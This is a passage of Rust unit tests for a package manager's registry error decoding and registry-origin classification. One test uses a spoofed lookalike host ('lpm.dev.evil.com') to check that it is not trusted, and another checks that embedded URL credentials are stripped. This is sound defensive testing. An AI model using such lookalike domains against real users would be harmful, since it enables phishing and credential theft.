        assert_eq!(answer.code.as_deref(), Some("AccessDenied"));
        assert_eq!(answer.message, "Request has expired & can't be used");
        assert_eq!(answer.request_id.as_deref(), Some("R2-7f"));

        let sniffed = decode_registry_error(
            404,
            &AnswerFacts::default(),
            "<Error><Code>NoSuchKey</Code></Error>",
            &custom(),
            NOTHING,
        );
        assert_eq!(sniffed.body_kind, RegistryBodyKind::Xml);
        assert!(!sniffed.message_from_registry);
        assert_eq!(
            sniffed.message,
            "npm.example.com answered HTTP 404 Not Found with the storage error NoSuchKey."
        );
    }

    #[test]
    fn keeps_a_wait_only_where_a_status_means_come_back_later() {
        let facts = AnswerFacts {
            retry_after_secs: Some(30),
            ..AnswerFacts::default()
        };
        assert_eq!(
            decode_registry_error(503, &facts, "", &lpm(), NOTHING).retry_after_secs,
            Some(30)
        );
        assert_eq!(
            decode_registry_error(403, &facts, "", &lpm(), NOTHING).retry_after_secs,
            None
        );
    }

    #[test]
    fn keeps_lpm_401s_a_refresh_cannot_fix_as_the_registrys_reason() {
        for code in LPM_UNAUTHORIZED_BEYOND_REFRESH {
            let body = serde_json::json!({
                "error": "Whoever created this organization token no longer has the role it needs.",
                "code": code,
            })
            .to_string();
            let error = unauthorized(&json(), &body, &lpm(), NOTHING);
            assert!(
                matches!(&error, LpmError::RegistryHttp(answer) if answer.status == 401 && answer.code.as_deref() == Some(code)),
                "{code}: {error:?}"
            );
            assert!(error.is_lpm_credential_failure());
            let LpmError::RegistryHttp(answer) = error else {
                unreachable!()
            };
            assert_eq!(
                answer.hint(),
                None,
                "the registry's message carries the advice"
            );
        }
        for body in [
            r#"{"error":"The lpm.dev token sent has expired.","code":"TOKEN_EXPIRED"}"#,
            r#"{"error":"needs a token","code":"AUTH_REQUIRED"}"#,
            "",
            "<html>401</html>",
        ] {
            assert!(
                matches!(
                    unauthorized(&json(), body, &lpm(), NOTHING),
                    LpmError::AuthRequired
                ),
                "{body}"
            );
        }
        assert!(matches!(
            unauthorized(&json(), r#"{"error":"bad token","code":"ORG_TOKEN_UNAVAILABLE"}"#, &custom(), NOTHING),
            LpmError::RegistryHttp(answer) if answer.registry_kind == RegistryKind::Custom
        ));
    }

    #[test]
    fn classifies_the_registry_a_request_went_to() {
        let url = |text: &str| reqwest::Url::parse(text).unwrap();
        let of =
            |text| RegistryOrigin::of(&url(text), "https://lpm.dev", "https://registry.npmjs.org");
        assert_eq!(of("https://lpm.dev/api/registry/x").kind, RegistryKind::Lpm);
        assert_eq!(
            of("https://registry.npmjs.org/react").kind,
            RegistryKind::Npm
        );
        assert_eq!(
            of("https://npm.pkg.github.com/x").kind,
            RegistryKind::Custom
        );
        assert_eq!(of("https://lpm.dev.evil.com/x").kind, RegistryKind::Custom);
        assert_eq!(
            of("https://user:secret@npm.example.com/x").origin,
            "https://npm.example.com"
        );
    }
}
